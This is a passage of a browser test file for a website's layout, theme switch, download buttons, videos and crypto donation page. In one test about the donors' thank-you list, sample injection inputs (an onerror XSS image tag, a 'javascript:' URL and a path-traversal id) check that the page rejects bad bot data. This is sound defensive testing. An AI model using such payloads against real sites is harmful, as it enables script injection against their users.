    assert.deepEqual(places, seen[start].places, `${where}: something at the top jumps when somebody comes from the start page`);
    assert.equal(wide, false, `${where}: the page is wider than its window`);
    assert.deepEqual([apart, fits], [true, true], `${where}: something at the top has no room`);
    assert.equal(look, 1, `${where}: the switch for the look must be there once, on a phone in the open menu`);
    assert.equal(button, width <= 860, `${where}: the button for the menu`);
    assert.equal(download, !button, `${where}: the button for the download`);
    if (button) {
      assert.equal(swapped, true, `${where}: with the open menu, the language and the look have no room at the top`);
      assert.deepEqual([closed, opened, high, languages], [0, all, 66, 7], `${where}: the button shows all links and languages, each large enough for a finger`);
      continue;
    }
    assert.deepEqual([lines, broken], [1, false], `${where}: the menu has more than one line`);
    assert.deepEqual([straight, inSight, closes], [true, true, true], `${where}: "More" is in line, opens in sight and closes with Escape`);
    assert.equal(inMore, width >= 1240 && width < 1440 ? 6 : 5, `${where}: Privacy is in "More" only where the row is full`);
    if (width >= 1240) assert.equal(high, 70, `${where}: the top has more than one line`);
    if (width >= 1240) assert.equal(beside, true, `${where}: the menu is not next to the name`);
  }
});

test("the switch changes the look of every page, and only this browser keeps it", { skip }, async () => {
  // What the page looks like before page.js and its content are there. So a wrong look can't be there for a moment.
  const watch = (name, data) => (typeof data === "string" && data.startsWith("<!doctype") ? withoutPolicy(data).replace("<body>", `<body><script>globalThis.first = getComputedStyle(document.body).backgroundColor</script>`) : data);
  const WHITE = "rgb(255, 255, 255)", DARK = "rgb(15, 17, 24)", TOP = "rgb(244, 245, 248)"; // the top is a little darker than a white page
  await drive("/", watch, async ({ run, until, size, go, click, computer, press, type }) => {
    const open = async (path) => {
      await go(path);
      await until(`location.pathname === "${path}" && document.readyState === "complete"`);
    };
    const look = () => run(`({ first, now: getComputedStyle(document.body).backgroundColor, top: getComputedStyle(document.querySelector("header")).backgroundColor,
      scheme: document.querySelector('meta[name="color-scheme"]').content,
      phone: [...document.querySelectorAll('meta[name="theme-color"]')].find((one) => matchMedia(one.media).matches).content,
      says: [...document.querySelectorAll(".look")].find((one) => one.checkVisibility())?.innerText.trim(), kept: localStorage.getItem("look") })`);
    const all = (first, now, scheme, says, kept) => ({ first, now, top: now === DARK ? DARK : TOP, phone: now === DARK ? "#0f1118" : "#f4f5f8", scheme, says, kept });
    const TO_LIGHT = "Switch to the light look", TO_DARK = "Switch to the dark look";
    await size(1440, 900);
    for (const [name, color, says] of [["light", WHITE, TO_DARK], ["dark", DARK, TO_LIGHT]]) {
      await computer(name);
      await open("/");
      assert.deepEqual(await look(), all(color, color, "light dark", says, null), `the page follows a ${name} computer`);
    }
    await click(".wide > .look");
    assert.deepEqual(await look(), all(DARK, WHITE, "light", TO_DARK, "light"), "a click changes it");
    for (const path of ["/errors/", "/donate/", "/404.html"]) {
      await open(path);
      if (path !== "/404.html") assert.deepEqual(await look(), all(WHITE, WHITE, "light", TO_DARK, "light"), `${path} keeps the choice`);
    }
    await open("/ckb/");
    await computer("light");
    await click(".wide > .look");
    assert.deepEqual(await look(), all(WHITE, DARK, "dark", "گۆڕین بۆ ڕووکاری ڕوون", "dark"), "also in another language, and against a light computer");

    // A phone has the switch at the top while its menu is open. The search is an icon until somebody presses it.
    await size(390, 800);
    await open("/errors/");
    await click(".menu");
    await click("nav .look");
    assert.deepEqual(await look(), all(DARK, WHITE, "light", TO_DARK, "light"), "with the open menu of a phone");
    await press("Escape");
    const field = () => run(`(({ width }) => width)(document.querySelector(".quick").getBoundingClientRect())`);
    assert.equal(await field(), 46);
    await click(".quick");
    await type("CSRF token mismatch.");
    await until(`document.querySelector(".quick .hits a")?.checkVisibility()`);
    assert.equal(await field(), 350);
    await click("footer");
    assert.equal(await field(), 46, "a tap next to it closes it");
  });
});

test("the switch works in a browser that keeps nothing", { skip }, async () => {
  const seen = await visit("/", (name, data) => {
    if (name === "/look.js") return `Object.defineProperty(globalThis, "localStorage", { get() { throw new Error("not allowed"); } });\nglobalThis.wrong = [];\naddEventListener("error", ({ message }) => wrong.push(message));\n${data}`;
    return name !== "/page.js" ? data : `${data}
      const color = () => getComputedStyle(document.body).backgroundColor;
      const seen = [color()];
      for (let i = 0; i < 2; i++) {
        document.querySelector(".look").click();
        seen.push(color());
      }
      fetch("/told", { method: "POST", body: JSON.stringify({ seen, wrong }) });`;
  }, ["--blink-settings=preferredColorScheme=1"]);
  assert.deepEqual(seen, { seen: ["rgb(255, 255, 255)", "rgb(15, 17, 24)", "rgb(255, 255, 255)"], wrong: [] });
});

test("the box and its buttons are in sight on a low screen, and the page grows on a very large one", { skip }, async () => {
  // A browser on a TV that shows everything at 150%, a small laptop, a normal screen, a large monitor and a 4K one.
  // On the start page also phones, and there the box for errors, or a link to it, must be in sight too.
  const seen = await visit("/privacy/", (name, data) => (name !== "/privacy/index.html" && name !== "/privacy/" ? data : withoutPolicy(data).replace("</body>", `<script type="module">
    if (self === top) {
      const seen = {};
      const phones = [[320, 568], [360, 640], [375, 553], [390, 664], [390, 844]];
      for (const [page, box] of [["/", ".words"], ["/share/", "#clean"], ["/ckb/", ".words"], ["/ku/", ".words"]]) for (const [width, height] of [[1280, 560], [1366, 650], [1920, 900], [2560, 1300], [3840, 2000], ...(box === ".words" ? phones : [])]) {
        const frame = document.createElement("iframe");
        frame.style = "width:" + width + "px;height:" + height + "px;border:0";
        frame.src = page;
        await new Promise((resolve) => { frame.onload = resolve; document.body.append(frame); });
        await frame.contentWindow.document.fonts.ready;
        const inside = frame.contentDocument;
        const end = Math.max(...[...inside.querySelectorAll(box + " .get a, " + box + " .buttons button")].filter((b) => b.offsetParent).map((b) => b.getBoundingClientRect().bottom));
        const toErrors = [...inside.querySelectorAll('.words a[href="#error"], #error h2')].filter((el) => el.offsetParent).map((el) => el.getBoundingClientRect().bottom);
        const first = box === ".words" ? Math.min(9999, ...toErrors) : 0;
        seen[page + " " + width + "x" + height] = { left: Math.round(height - end), errors: Math.round(height - first), part: inside.querySelector(box).getBoundingClientRect().width / width, wide: inside.documentElement.scrollWidth > width };
        frame.remove();
      }
      await fetch("/told", { method: "POST", body: JSON.stringify(seen) });
    }
  </script></body>`)));
  assert.equal(Object.keys(seen).length, 35);
  for (const [where, { left, errors, part, wide }] of Object.entries(seen)) {
    assert.ok(left >= 0, `${where}: the button is ${-left} pixels below the screen`);
    assert.ok(errors >= 0, `${where}: nothing on the screen leads to the box for errors, it is ${-errors} pixels lower`);
    assert.ok(part > 0.25, `${where}: the box takes only ${Math.round(part * 100)}% of the screen`);
    assert.equal(wide, false, `${where}: the page is wider than its window`);
  }
});

test("the start page and install/ mark the download for this computer", { skip }, async () => {
  for (const [platform, button, own] of [["Win32", "Oopsdex-setup.exe", "exe"], ["MacIntel", "Oopsdex.dmg", "dmg"], ["Linux x86_64", "#download", "deb"], ["iPhone", "Oopsdex-setup.exe", "exe"]]) {
    for (const page of ["/", "/install/"]) {
      const seen = await visit(page, (name, data) => (name !== "/page.js" ? data : `
        Object.defineProperty(navigator, "userAgentData", { value: undefined });
        Object.defineProperty(navigator, "platform", { value: "${platform}" });
        ${data}
        const shown = [...document.querySelectorAll(".get")].filter((get) => get.checkVisibility());
        fetch("/told", { method: "POST", body: JSON.stringify({ buttons: shown.map((get) => get.querySelector("a").getAttribute("href").split("/").pop()),
          own: [...document.querySelectorAll(".files .own .button")].map((a) => a.id) }) });`));
      assert.deepEqual(seen, { buttons: page === "/" ? [button] : [], own: [`get-${own}`] }, `${platform} ${page}`);
    }
  }
});

test("a computer with an ARM chip gets the files for it", { skip }, async () => {
  const ask = '{ getHighEntropyValues: async () => ({ architecture: "arm" }) }';
  for (const [platform, chrome, button, files] of [
    ["Linux aarch64", "undefined", "#download", ["Oopsdex-setup-arm64.exe", "Oopsdex.dmg", "oopsdex-app-arm64.deb", "oopsdex-app-arm64.rpm"]],
    ["Win32", ask, "Oopsdex-setup-arm64.exe", ["Oopsdex-setup-arm64.exe", "Oopsdex.dmg", "oopsdex-app-arm64.deb", "oopsdex-app-arm64.rpm"]],
    ["MacIntel", ask, "Oopsdex.dmg", ["Oopsdex-setup.exe", "Oopsdex.dmg", "oopsdex-app.deb", "oopsdex-app.rpm", "Oopsdex.AppImage"]],
  ]) {
    const seen = await visit("/", (name, data) => (name !== "/page.js" ? data : `
      Object.defineProperty(navigator, "userAgentData", { value: ${chrome} });
      Object.defineProperty(navigator, "platform", { value: "${platform}" });
      ${data}
      const last = (all) => [...document.querySelectorAll(all)].filter((a) => a.checkVisibility()).map((a) => a.getAttribute("href").split("/").pop());
      setTimeout(() => fetch("/told", { method: "POST", body: JSON.stringify({ button: last(".get .button:first-child")[0], files: last('.files [id^="get-"]') }) }), 100);`));
    assert.deepEqual(seen, { button, files }, platform);
  }
});

test("a button stops the videos, and a phone loads nothing of them", { skip }, async () => {
  const loaded = [];
  const count = (name, data) => {
    if (name.startsWith("/demos/")) loaded.push(name);
    return data;
  };
  await drive("/", count, async ({ run, until, size, go, click, still }) => {
    await size(390, 844);
    await go("/");
    await until(`document.readyState === "complete" && document.querySelectorAll(".stop").length === 8`);
    await run("scrollTo(0, document.body.scrollHeight), 0");
    await new Promise((done) => setTimeout(done, 500));
    assert.deepEqual(loaded, [], "a phone hides the videos, but it loads something of them");

    await size(1280, 900);
    await until(`document.querySelectorAll(".stop").length === 8`);
    const now = () => run(`[".demo video", ".stop"].map((all) => document.querySelector(all)).map((one) => one.ariaLabel?.startsWith("P") ? one.ariaLabel : one.paused)`);
    await run(`document.querySelector(".demo").scrollIntoView({ block: "center" }), 0`);
    await until(`!document.querySelector(".demo video").paused`);
    assert.deepEqual(await now(), [false, "Pause the video"]);
    for (let i = 0; i < 100 && !loaded.includes("/demos/check-light.jpg"); i++) await new Promise((done) => setTimeout(done, 50));
    assert.ok(loaded.includes("/demos/check-light.jpg"), loaded.join());
    await click(".stop");
    assert.deepEqual(await now(), [true, "Play the video"]);
    // It stays like that after somebody scrolls away and back.
    await run("scrollTo(0, 0), 0");
    await new Promise((done) => setTimeout(done, 300));
    await run(`document.querySelector(".demo").scrollIntoView({ block: "center" }), 0`);
    await new Promise((done) => setTimeout(done, 300));
    assert.deepEqual(await now(), [true, "Play the video"]);
    await click(".stop");
    await until(`!document.querySelector(".demo video").paused`);

    // Each video is there twice. The dark one only loads after somebody wants the dark look, and then the light one stops.
    assert.deepEqual(loaded.filter((name) => name.includes("-dark")), []);
    await run(`document.documentElement.dataset.look = "dark", document.querySelector(".demo.in-dark").scrollIntoView({ block: "center" }), 0`);
    await until(`!document.querySelector(".demo.in-dark video").paused && document.querySelector(".demo.in-light video").paused`);
    assert.ok(loaded.includes("/demos/check-dark.mp4"), loaded.join());
    await run(`document.documentElement.dataset.look = "light", 0`);

    // Who wants less motion can start one, and nothing moves before.
    await still();
    await go("/?still");
    await until(`location.search === "?still" && document.querySelectorAll(".stop").length === 8`);
    await run(`document.querySelector(".demo").scrollIntoView({ block: "center" }), 0`);
    await new Promise((done) => setTimeout(done, 300));
    assert.deepEqual(await now(), [true, "Play the video"]);
    await click(".stop");
    await until(`!document.querySelector(".demo video").paused`);
  });
});

// People send money to what this page shows and copies, so it must be the address of the chosen network.
test("the page donate/ shows and copies the right address", { skip }, async () => {
  const seen = await visit("/donate/", (name, data) => (name !== "/donate.js" ? data : `
    let saved = "";
    Object.defineProperty(navigator, "clipboard", { value: { writeText: async (text) => { saved = text; } } });
    ${data}
    const seen = [];
    whole.hidden = false; // the whole address, which stays open for all of them
    const shown = (all) => [...send.querySelectorAll(all)].filter((part) => part.checkVisibility());
    for (const coin of method.querySelectorAll('[name="coin"]')) {
      coin.click();
      form.querySelector("button").click();
      if (send.hidden) method.requestSubmit();
      if (send.hidden) document.getElementById("without").click();
      const networks = [...send.querySelectorAll('[name="' + coin.value + '"]')];
      for (const network of networks.length ? networks : [null]) {
        network?.click();
        where.click();
        await new Promise((done) => setTimeout(done));
        seen.push({ coin: coin.value, title: sum.ariaLabel ?? sum.textContent, tea: shown(".buy b").map((name) => name.textContent), of: shown(".buy small").map((part) => part.textContent), network: network?.parentElement.querySelector("b").textContent, only: shown(".only").map((part) => part.innerText.trim()),
          short: [...send.querySelectorAll("[data-short]:not([hidden])")].map((part) => part.textContent),
          codes: shown("code").map((code) => code.textContent), pictures: shown(".qr").length, copied: saved, fee: !fee.hidden, buttons: shown("button").map((part) => part.id).filter((id) => id !== "paid") });
      }
      dialog.close();
    }
    await fetch("/told", { method: "POST", body: JSON.stringify(seen) });`));
  const ethereum = /^0x[0-9a-fA-F]{40}$/; // the same address on all of these
  const formats = { Bitcoin: /^(bc1|1|3)/, Ethereum: ethereum, "BNB Chain": ethereum, Base: ethereum, Arbitrum: ethereum, Polygon: ethereum, Solana: /^[1-9A-HJ-NP-Za-km-z]{43,44}$/, Tron: /^T[1-9A-HJ-NP-Za-km-z]{33}$/ };
  assert.equal(seen.length, 17, JSON.stringify(seen));
  for (const { coin, title, tea, of, network, only, short: [part, ...parts], codes, pictures, copied, fee, buttons } of seen) {
    const short = coin.toUpperCase();
    const name = network ?? { btc: "Bitcoin", sol: "Solana" }[coin];
    assert.equal(title, coin.startsWith("usd") ? `Send 2.5 ${short}` : `Send $2.50 in ${short}`);
    assert.deepEqual([tea, of], [["Small tea"], [`$2.50 in ${short}, on ${name}`]]);
    assert.deepEqual([codes.length, pictures, parts], [1, 1, []], "exactly one address");
    assert.match(only.join(" "), /^Compare it after you paste it/);
    const [start, end] = part.split("…");
    assert.ok(copied.startsWith(start) && copied.endsWith(end) && start.replace(/^(0x|bc1p|T)/, "").length >= 6 && end.length >= 6, part);
    assert.deepEqual(buttons, ["back", ...(coin.startsWith("usd") ? ["much"] : []), "copy"]);
    assert.equal(copied, codes[0]);
    assert.match(copied, formats[name], `${short} on ${name}`);
    assert.equal(fee, ["Bitcoin", "Ethereum", "Tron"].includes(name), `the fee of ${short} on ${name}`);
  }
});

test("donate/ asks for the amount before its window opens, and keeps it", { skip }, async () => {
  const seen = await visit("/donate/", (name, data) => (name !== "/donate.js" ? data : data + `
    const seen = {};
    const write = (text) => { dollars.value = text; dollars.dispatchEvent(new Event("input", { bubbles: true })); form.requestSubmit(); };
    const now = () => [dialog.open, steps.find((one) => !one.hidden).id, document.activeElement.id || document.activeElement.value];
    const without = document.getElementById("without");
    form.querySelector("button").click();
    seen.first = [...now(), dollars.value];
    method.requestSubmit();
    seen.name = now();
    document.getElementById("change").click();
    seen.change = now();
    dialog.close();
    form.querySelector('[value="10"]').click();
    seen.pot = dollars.value;
    seen.closed = own.open;
    for (const text of ["", "ten", "-5", "1e3", "2.49", "3.234", "99.000", "1,0000", "99,00,0", "150,000"]) { write(text); seen[text] = [dialog.open, own.open, odd.textContent, now()[2]]; }
    for (const text of ["7.50", "2.50", "2.6", "4,99", "5", "12,5", "\u0661\u0662", "\u06f1\u06f2", "99,000", "$1,234.56", "\u0669\u0669\u066c\u0660\u0660\u0660", "$ 20"]) {
      dialog.close();
      write(text);
      if (send.hidden) { method.requestSubmit(); without.click(); }
      seen[text] = [sum.ariaLabel, chosen("teas")?.value, send.querySelector("[data-coin]:not([hidden]) .buy").innerText.replaceAll("\\n", " ").trim(), send.querySelector("[data-coin]:not([hidden]) use").getAttribute("href")];
    }
    dialog.querySelector(".close").click();
    await new Promise((done) => setTimeout(done, 50));
    seen.left = [dialog.open, document.activeElement.id];
    form.querySelector("button").click();
    seen.again = [...now(), sum.ariaLabel];
    document.getElementById("back").click();
    seen.back = [...now(), dollars.value];
    // Safari empties the field when somebody comes back from another page, like the one of a wallet.
    without.click();
    dollars.value = "";
    send.querySelector('[name="usdt"][value="polygon"]').click();
    seen.safari = [sum.ariaLabel];
    dispatchEvent(new PageTransitionEvent("pageshow", { persisted: true }));
    seen.safari.push(dollars.value);
    await fetch("/told", { method: "POST", body: JSON.stringify(seen) });`));
  const number = [false, true, "Please write only a number, like 10.", "dollars"];
  assert.deepEqual(seen, {
    first: [true, "method", "usdt", "2.50"], name: [true, "ask", "nick"], change: [true, "method", "usdt"], pot: "10", closed: false,
    "": number, ten: number, "-5": number, "1e3": number, 2.49: [false, true, "Please write at least 2.50.", "dollars"], 3.234: number, "99.000": number, "1,0000": number, "99,00,0": number, "150,000": number,
    "7.50": ["Send 7.5 USDT", "7.50", "Mug $7.50 in USDT, on Solana Change", "#mug"], "2.50": ["Send 2.5 USDT", "2.50", "Small tea $2.50 in USDT, on Solana Change", "#cup"], 2.6: ["Send 2.6 USDT", null, "Your tea $2.60 in USDT, on Solana Change", "#cup"],
    "4,99": ["Send 4.99 USDT", null, "Your tea $4.99 in USDT, on Solana Change", "#cup"], 5: ["Send 5 USDT", "5", "4 teas $5 in USDT, on Solana Change", "#tray"], "12,5": ["Send 12.5 USDT", null, "Your tea $12.50 in USDT, on Solana Change", "#teapot"],
    "\u0661\u0662": ["Send 12 USDT", null, "Your tea $12 in USDT, on Solana Change", "#teapot"], "\u06f1\u06f2": ["Send 12 USDT", null, "Your tea $12 in USDT, on Solana Change", "#teapot"], "99,000": ["Send 99000 USDT", null, "Your tea $99,000 in USDT, on Solana Change", "#teapot"], "$1,234.56": ["Send 1234.56 USDT", null, "Your tea $1,234.56 in USDT, on Solana Change", "#teapot"],
    "\u0669\u0669\u066c\u0660\u0660\u0660": ["Send 99000 USDT", null, "Your tea $99,000 in USDT, on Solana Change", "#teapot"], "$ 20": ["Send 20 USDT", null, "Your tea $20 in USDT, on Solana Change", "#teapot"],
    left: [false, "dollars"], again: [true, "send", "sum", "Send 20 USDT"], back: [true, "ask", "nick", "$ 20"], safari: ["Send 20 USDT", "20"],
  });
});

test("the thank-you list of donate/ has pages", { skip }, async () => {
  // The website of a test has no gifts, so this one gets its own 12, without any address.
  const list = `<ul class="teas" id="teas" data-checked="0">${Array.from({ length: 12 }, (_, i) => `<li>Tea ${i + 1}</li>`).join("")}</ul>`;
  const steps = await visit("/donate/?page=2", (name, data) => name !== "/donate/" ? data : withoutPolicy(data)
    .replace(/<ul class="teas"[^>]*>\s*<\/ul>/, list)
    .replace("</body>", `<script type="module">
      const wait = () => new Promise((resolve) => setTimeout(resolve, 150));
      const say = () => ({ address: location.search + location.hash, focus: document.activeElement.textContent,
        teas: [...document.querySelectorAll(".teas li")].filter((li) => li.checkVisibility()).map((li) => li.textContent.slice(4)),
        pages: [...document.querySelectorAll("#pages:not([hidden]) > *")].map((el) => el.textContent + (el.ariaCurrent ? "*" : "")).join(" ") });
      const steps = [];
      while (!document.querySelector("#pages a") || document.readyState !== "complete") await wait(); // before that, Chrome takes the focus away once more
      steps.push(say());
      document.querySelector('#pages [rel="next"]').click(); await wait(); steps.push(say());
      history.back(); await wait(); await wait(); steps.push(say());
      document.querySelector('#pages [rel="prev"]').click(); await wait(); steps.push(say());
      await fetch("/told", { method: "POST", body: JSON.stringify(steps) });
    </script></body>`));
  const [second, third, back, first] = steps;
  assert.deepEqual([second.teas, second.pages], [["6", "7", "8", "9", "10"], "Back 1 2* 3 Next"]);
  assert.deepEqual([third.teas, third.pages, third.address, third.focus], [["11", "12"], "Back 1 2 3*", "?page=3#thanks", "3"]);
  assert.deepEqual([back.teas, back.address], [second.teas, "?page=2"]);
  assert.deepEqual([first.teas, first.pages, first.address], [["1", "2", "3", "4", "5"], "1* 2 3 Next", "#thanks"]);
});

// The build writes the list, and our bot has the names that are newer. It is only played here.
test("the thank-you list of donate/ takes the newest names from our bot", { skip }, async () => {
  const id = (letter) => letter.repeat(87), now = Math.floor(Date.now() / 1000), year = new Date().getUTCFullYear();
  const day = Date.UTC(year, 0, 5) / 1000, older = Date.UTC(2025, 11, 25) / 1000;
  const sara = { id: id("1"), coin: "usdt", network: "solana", amount: "4.993172", time: day, name: "Sara", fresh: true };
  const teas = [sara, { id: `0x${"a1".repeat(32)}`, coin: "eth", network: "base", amount: "0.002", time: older }, { id: "b2".repeat(32), coin: "btc", network: "bitcoin", amount: "0.0001", time: older },
    { id: id("4"), coin: "doge", network: "dogecoin", amount: "5", time: older }]; // a coin that this page doesn't have
  const many = Array.from({ length: 12 }, (_, i) => ({ ...sara, id: id("ABCDEFGHJKLM"[i]), name: `Tea ${i + 1}` }));
  const built = `<ul class="teas" id="teas" data-checked="${now}"><li data-tea="usdt ${sara.id}">old</li><li data-tea="usdt ${id("9")}">other</li></ul>`;
  let answer, own; // what the bot says, and what the build wrote
  const page = (name, data) => {
    if (name === "/teas.js") {
      assert.ok(data.includes('const BOT = "https://mcp.oopsdex.com/teas";'));
      return `const answer = ${JSON.stringify(answer)};
        globalThis.fetch = async (url, options) => {
          globalThis.asked = [url, options.method ?? "GET", options.credentials, options.referrerPolicy];
          setTimeout(() => { globalThis.done = true; }, 50);
          if (!answer) throw new TypeError("Failed to fetch");
          return new Response(answer[1], { status: answer[0] });
        };
        ${data}`;
    }
    return name.endsWith("/donate/") && own ? data.replace(/<ul class="teas"[^>]*>\s*<\/ul>/, own).replace('<p id="far" hidden>', '<p id="far">').replace('<p id="nobody">', '<p id="nobody" hidden>') : data;
  };
  await drive("/donate/", page, async ({ run, until, go, size }) => {
    const open = async (path, says, list) => {
      [answer, own] = [says && [says.status ?? 200, typeof says.body === "string" ? says.body : JSON.stringify(says)], list];
      await go("/404.html");
      await until('location.pathname === "/404.html"');
      await go(path);
      await until(`location.pathname === ${JSON.stringify(path.split("?")[0])} && document.readyState === "complete" && globalThis.done`);
      return run(`({
        rows: [...document.querySelectorAll("#teas li")].filter((li) => li.checkVisibility()).map((li) => li.innerText.replace(/\\s+/g, " ").trim()),
        links: [...document.querySelectorAll("#teas a")].map((a) => a.getAttribute("href")),
        cups: [...document.querySelectorAll("#teas use")].map((use) => use.getAttribute("href")).join(),
        text: [...document.querySelectorAll("#far, #nobody, #unnamed")].filter((one) => one.checkVisibility()).map((one) => one.id),
        pages: [...document.querySelectorAll("#pages > *")].filter((one) => one.checkVisibility()).map((one) => one.textContent).join(" "),
        html: document.querySelector("#teas li")?.outerHTML.replace(/\\s+/g, " "), evil: globalThis.evil ?? 0 })`);
    };
    // The first tea comes from the bot, also if this build had none.
    let seen = await open("/donate/", { checked: now, teas, names: [] });
    assert.deepEqual(seen.rows, ["Sara bought 4 teas 5 January, Solana 5 USDT See the payment", "Somebody bought a small tea 25 December 2025, Base 0.002 ETH See the payment", "Somebody bought a small tea 25 December 2025 0.0001 BTC See the payment"]);
    assert.deepEqual(seen.links, [`https://explorer.solana.com/tx/${sara.id}`, `https://basescan.org/tx/${teas[1].id}`, `https://mempool.space/tx/${teas[2].id}`]);
    assert.deepEqual([seen.cups, seen.text, seen.pages], ["#tray,#cup,#cup", ["far", "unnamed"], ""]);
    // The glass has the new 4.993172 dollars too, like the 5 in the list. Only a build knows what the ETH and the BTC are worth.
    const glass = () => run(`[document.querySelector("#goal h2").textContent, ...[...document.querySelectorAll("#goal rect")].map((one) => one.getAttribute("y"))]`);
    assert.deepEqual(await glass(), ["$5 of $99", "97.9", "97.9"]);
    // Exactly what donate.html writes, see TestThanksPage.
    assert.equal(seen.html, `<li data-tea="usdt ${sara.id}"> <svg class="cup" aria-hidden="true"><use href="#tray"></use></svg> <p><b dir="auto">Sara</b> <span>bought 4 teas</span> <span>5 January, Solana</span></p> <p class="paid"><span class="much" translate="no" dir="ltr"><img src="../coins/usdt.svg" alt="" width="28" height="28">5 <small>USDT</small></span> <a href="https://explorer.solana.com/tx/${sara.id}" rel="noopener">See the payment</a></p> </li>`);
    assert.deepEqual(await run("asked"), ["https://mcp.oopsdex.com/teas", "GET", "omit", "no-referrer"]);

    // A tea of this build is in its sum already, and the glass never gets fuller than full.
    await open("/donate/", { checked: now + 5, teas }, built);
    assert.equal((await glass())[0], "$0 of $99");
    await open("/donate/", { checked: now, teas: [{ ...sara, amount: "500" }] });
    assert.deepEqual(await glass(), ["$500 of $99", "24.0", "24.0"]);

    // In the other languages, all words come from the page.
    seen = await open("/ar/donate/", { checked: now, teas });
    assert.match(seen.rows[0], /يناير/);
    assert.doesNotMatch(seen.rows.join(), /Somebody|bought|December|See the/);
    assert.deepEqual(await run(`[document.documentElement.dir, document.querySelector(".much").getBoundingClientRect().left < document.querySelector("#teas b").getBoundingClientRect().left]`), ["rtl", true]);

    seen = await open("/donate/?page=2", { checked: now, teas: many });
    assert.deepEqual([seen.rows.map((row) => row.split(" ")[1]), seen.pages], [["6", "7", "8", "9", "10"], "Back 1 2 3 Next"]);

    // Long names and amounts break nothing, also on a small phone.
    const long = [{ ...sara, name: "W".repeat(30) }, { ...sara, id: "c3".repeat(32), coin: "btc", network: "bitcoin", amount: "0.00004217", name: "هێمن کەریم" }, { ...sara, id: id("7"), amount: "99999.993172", name: undefined }];
    for (const path of ["/donate/", "/ar/donate/", "/ckb/donate/", "/ku/donate/", "/pt-br/donate/", "/tr/donate/"]) {
      for (const width of [320, 390, 1440]) {
        await size(width, 800);
        await open(path, { checked: now, teas: long });
        assert.deepEqual(await run(`(() => {
          const box = (one) => one.getBoundingClientRect(), rows = [...document.querySelectorAll("#teas li")];
          const inside = (a, b) => a.left >= b.left && a.right <= b.right + .5 && a.top >= b.top && a.bottom <= b.bottom;
          const meet = (a, b) => a.left < b.right && a.right > b.left && a.top < b.bottom && a.bottom > b.top;
          return [document.documentElement.scrollWidth > innerWidth, rows.length, rows.every((row) => [...row.querySelectorAll("b, span, a, svg, img, small")].every((one) => inside(box(one), box(row)))),
            rows.some((row) => meet(box(row.querySelector(".paid")), box(row.querySelector("p"))))];
        })()`), [false, 3, true, false], `${path} ${width}`);
      }
    }
    await size(1200, 900);

    // Which list is newer?
    const both = { checked: now, teas: [sara, { ...sara, id: id("9"), name: "Tom", fresh: undefined }, { ...sara, id: id("8"), name: "Our own money" }] };
    const first = (rows) => rows.map((row) => row.split(" ")[0]);
    seen = await open("/donate/", both, built);
    assert.deepEqual(first(seen.rows), ["Sara", "Tom", "Our"], "the same build, or a newer one");
    seen = await open("/donate/", { ...both, checked: now - 600 }, built);
    assert.deepEqual(first(seen.rows), ["Sara", "other"], "this page is newer, so only a name that no build has counts");
    seen = await open("/donate/", { checked: now + 5, teas: [] }, built);
    assert.deepEqual([seen.rows, seen.text], [[], ["nobody"]], "the only tea was our own money");

    // If the bot is down, or says something strange, the list of the build stays.
    const evil = '<img src=x onerror="globalThis.evil = 1">';
    for (const [why, says] of Object.entries({
      down: null, busy: { status: 503, body: "" }, page: { body: "<html>" }, nothing: { body: "null" }, text: { body: '"teas"' }, "without a time": { teas }, "only names": { names: [] }, "no list": { checked: now, teas: {} },
      "a tea that is null": { checked: now, teas: [null] }, "too many": { checked: now, teas: Array(201).fill(sara) },
      ...Object.fromEntries([{ id: "javascript:alert(1)" }, { id: `${id("1")}/../../evil` }, { id: 5 }, { amount: "1e5" }, { amount: evil }, { time: "2027" }, { time: 1e15 }, { name: evil }, { name: "evil.com" }, { name: "a".repeat(31) }, { name: ["Sara"] }, { coin: null }, { network: {} }]
        .map((change) => [JSON.stringify(change), { checked: now, teas: [sara, { ...sara, ...change }] }])),
    })) {
      seen = await open("/donate/", says, built);
      assert.deepEqual([seen.rows, seen.evil], [["old", "other"], 0], why);
    }
    for (const change of [{ coin: '"]' }, { network: '"]' }, { coin: "constructor" }, { network: "tron2" }]) {
      seen = await open("/donate/", { checked: now, teas: [sara, { ...sara, ...change }] }, built);
      assert.equal(seen.rows.length, 1, "the page doesn't know this coin or network");
    }
  });
});

// Somebody who sent a tea adds a name. The bot is only played here: nothing leaves this computer.
test("a name on the thank-you list gets its own amount, and the page waits for it", { skip }, async () => {
  // A pretend bot, because the tests never reach the real one. "works" says what it answers next.
  const bot = `
    const real = fetch;
    const asked = globalThis.asked = JSON.parse(sessionStorage.getItem("asked")) ?? [];
    globalThis.works = Number(sessionStorage.getItem("works"));
    Object.defineProperty(navigator, "clipboard", { value: { writeText: async (text) => { globalThis.copied = text; } } });
    globalThis.fetch = async (url, options) => {
      if (url === "https://mcp.oopsdex.com/teas") return Response.json({ checked: 4e9, teas: globalThis.teas ?? [] });
      if (!url.startsWith("https://mcp.oopsdex.com/tea")) return real(url, options);
      const wish = JSON.parse(options.body);
      asked.push(wish);
      sessionStorage.setItem("asked", JSON.stringify(asked));
      if (works === 0) throw new TypeError("Failed to fetch");
      if (!url.endsWith("/look")) return works === 503 ? new Response(null, { status: 503 }) : Response.json({ amount: (wish.dollars - 0.006828).toFixed(6), ticket: "ticket of " + wish.name + " " + wish.network });
      if (works !== 200 && works !== 201) return new Response(null, { status: works });
      return Response.json({ amount: works === 200 ? "2.493172" : "0.9", coin: "usdt", sure: works === 200 });
    };`;
  // The page asks every 0.2 seconds here, and only 8 times.
  const page = (name, data) => {
    if (name === "/donate.js") return data.replace("30_000", "100");
    if (name !== "/tea.js") return data;
    assert.ok(data.includes("const AGAIN = 20_000;") && data.includes("const MOST = 45;"));
    return data.replace("const BOT", `${bot}\nconst BOT`).replace("20_000", "200").replace("MOST = 45", "MOST = 8");
  };
  await drive("/donate/", page, async ({ run, until, size, go, type, press, click, clickAt }) => {
    const $ = (selector) => `document.querySelector(${JSON.stringify(selector)})`;
    const plain = (text) => text.replace(/[\u2066-\u2069]/g, "");
    const text = async (selector) => plain(await run(`${$(selector)}.innerText`));
    const sum = async () => plain(await run(`${$("#sum")}.ariaLabel ?? ${$("#sum")}.innerText`));
    const sees = (selector) => run(`${$(selector)}.checkVisibility()`);
    const works = (status) => run(`sessionStorage.setItem("works", ${status}), globalThis.works = ${status}`);
    const focus = () => run("document.activeElement.id");
    const stored = async () => JSON.parse(await run('localStorage.getItem("tea")'));
    const ready = async (path) => {
      await go("/404.html");
      await until('location.pathname === "/404.html"');
      await go(path);
      await until(`location.pathname === ${JSON.stringify(path)} && document.readyState === "complete" && globalThis.asked && ${$("#count")}.textContent`);
    };

    await size(390, 664);
    await ready("/donate/");
